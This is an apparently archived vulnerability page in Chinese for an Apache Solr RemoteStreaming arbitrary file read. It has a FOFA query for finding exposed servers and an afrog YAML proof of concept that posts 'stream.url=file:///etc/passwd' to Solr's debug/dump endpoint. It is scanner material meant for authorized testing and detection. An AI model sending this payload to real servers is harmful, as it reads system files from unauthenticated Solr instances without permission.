---
title: 'apache-solr-remotestreaming-anyfileread: Apache Solr RemoteStreaming 任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Solr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/apache-solr-remotestreaming-anyfileread.yaml
biupoc_url: https://poc.biu.life/ti/Bu8fCgSLgKjZpq7nM9ayT4666EE3l1vM4JU1xb3Gj9aK2xPPEj8owS4i7973AbOjBZLZbaIEg7j54nD32SemlPNcJZx5zW92Fow7fKpLTINiQZ9JCD5K_iVz8zy7d7S4cNA
references:
- https://github.com/tzwlhack/Vulnerability/blob/main/Apache%20Solr%20stream.url%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- http://joker-vip.github.io/2022/01/12/Apache%20Solr%20RemoteStreaming%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E5%92%8C%20SSRF/
- https://zhuanlan.zhihu.com/p/795044428
- https://www.h3c.com/cn/d_202112/1519661_30003_0.htm
- https://www.aliyun.com/notice/112887
- https://blog.csdn.net/weixin_44309905/article/details/151930110
- https://www.cnblogs.com/hack404/p/14671169.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/middleware/Apache-Solr-stream.url-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://nic.btbu.edu.cn/wlaq/tgyj/6dea60c5b8e14c1a97442f3e58bcc29d.htm
- https://cloud.tencent.com/developer/article/2304645
- https://www.a1ee.cn/simaple/apache-solr%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%9620210318%E7%88%86%E5%87%BA/
- https://www.ruijie.com.cn/cp/xw-cp-aq/86950
- https://juejin.cn/post/6974959613767024647
- https://m.freebuf.com/vuls/266742.html
- https://cn-sec.com/archives/1085294.html
- https://www.modb.pro/db/122538
- https://zhuanlan.zhihu.com/p/358147178
- https://www.ksyun.com/cms/notice/205.html
- https://threatprotect.qualys.com/2021/03/18/apache-solr-arbitrary-file-read-vulnerability-zero-day/
- https://nsfocusglobal.com/apache-solr-arbitrary-file-read-and-ssrf-vulnerability-threat-alert/
---

# apache-solr-remotestreaming-anyfileread: Apache Solr RemoteStreaming 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bu8fCgSLgKjZpq7nM9ayT4666EE3l1vM4JU1xb3Gj9aK2xPPEj8owS4i7973AbOjBZLZbaIEg7j54nD32SemlPNcJZx5zW92Fow7fKpLTINiQZ9JCD5K_iVz8zy7d7S4cNA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Solr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ApacheSolr是一个功能强大的开源搜索服务器，它支持REST风格API。在ApacheSolr未开启认证的情况下，攻击者可直接构造特定请求开启特定配置，并最终造成任意文件读取。fofa: app="APACHE-Solr"

## PoC

```yaml
id: apache-solr-remotestreaming-anyfileread

info:
  name: Apache Solr RemoteStreaming 任意文件读取
  author: daffainfo
  severity: high
  verified: false
  description: |-
    ApacheSolr是一个功能强大的开源搜索服务器，它支持REST风格API。在ApacheSolr未开启认证的情况下，攻击者可直接构造特定请求开启特定配置，并最终造成任意文件读取。
    fofa: app="APACHE-Solr"
  reference:
    - https://mp.weixin.qq.com/s/VMZfbUClU8I72pAzzitAOA
  tags: apache,solr,fileread
  created: 2023/12/29

rules:
  r0:
    request:
      method: POST
      path: /solr/demo/debug/dump?param=ContentStreams
      body: |
        stream.url=file:///etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_apache-solr-remotestreaming-anyfileread-apache-solr-remotestreaming-任意文件读取.yaml`](../../pocs/2025/2025_apache-solr-remotestreaming-anyfileread-apache-solr-remotestreaming-任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/apache-solr-remotestreaming-anyfileread.yaml
- https://github.com/tzwlhack/Vulnerability/blob/main/Apache%20Solr%20stream.url%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- http://joker-vip.github.io/2022/01/12/Apache%20Solr%20RemoteStreaming%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E5%92%8C%20SSRF/
- https://zhuanlan.zhihu.com/p/795044428
- https://www.h3c.com/cn/d_202112/1519661_30003_0.htm
- https://www.aliyun.com/notice/112887
- https://blog.csdn.net/weixin_44309905/article/details/151930110
- https://www.cnblogs.com/hack404/p/14671169.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/middleware/Apache-Solr-stream.url-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://nic.btbu.edu.cn/wlaq/tgyj/6dea60c5b8e14c1a97442f3e58bcc29d.htm
- https://cloud.tencent.com/developer/article/2304645
- https://www.a1ee.cn/simaple/apache-solr%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%9620210318%E7%88%86%E5%87%BA/
- https://www.ruijie.com.cn/cp/xw-cp-aq/86950
- https://juejin.cn/post/6974959613767024647
- https://m.freebuf.com/vuls/266742.html
- https://cn-sec.com/archives/1085294.html
- https://www.modb.pro/db/122538
- https://zhuanlan.zhihu.com/p/358147178
- https://www.ksyun.com/cms/notice/205.html
- https://threatprotect.qualys.com/2021/03/18/apache-solr-arbitrary-file-read-vulnerability-zero-day/
- https://nsfocusglobal.com/apache-solr-arbitrary-file-read-and-ssrf-vulnerability-threat-alert/
